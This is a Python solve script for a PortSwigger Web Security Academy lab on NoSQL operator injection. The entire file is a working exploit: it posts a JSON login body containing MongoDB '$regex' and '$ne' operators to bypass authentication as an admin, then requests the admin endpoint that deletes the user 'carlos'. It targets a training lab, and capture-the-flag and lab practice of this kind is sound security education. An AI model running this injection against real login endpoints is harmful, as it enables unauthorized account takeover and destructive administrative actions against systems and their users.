#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: Exploiting NoSQL operator injection to bypass authentication.

Injects MongoDB $regex and $ne operators into the JSON login body to bypass
authentication and log in as the admin user, then deletes carlos.
"""

import argparse
import re
import requests
import urllib3

urllib3.disable_warnings()


def bypass_login(lab_host: str) -> requests.Session:
    session = requests.Session()
    session.verify = False

    payload = {"username": {"$regex": "admin.*"}, "password": {"$ne": ""}}
    resp = session.post(
        f"https://{lab_host}/login",
        json=payload,
        allow_redirects=True,
    )

    if "admin" in resp.url or resp.status_code == 200:
        print(f"[+] Logged in. Final URL: {resp.url}")
    else:
        print(f"[-] Login may have failed: {resp.status_code}")

    return session


def delete_carlos(session: requests.Session, lab_host: str) -> None:
    resp = session.get(f"https://{lab_host}/admin/delete?username=carlos")
    print("[+] Carlos deleted." if resp.status_code in (200, 302) else f"[-] {resp.status_code}")


def main():
    parser = argparse.ArgumentParser(
        description="NoSQL operator injection auth bypass — log in as admin and delete carlos"
    )
    parser.add_argument("lab_host", help="Lab hostname (e.g. LAB-ID.web-security-academy.net)")
    args = parser.parse_args()

    print("[*] Injecting $regex/$ne operators into login...")
    session = bypass_login(args.lab_host)
    delete_carlos(session, args.lab_host)


if __name__ == "__main__":
    main()
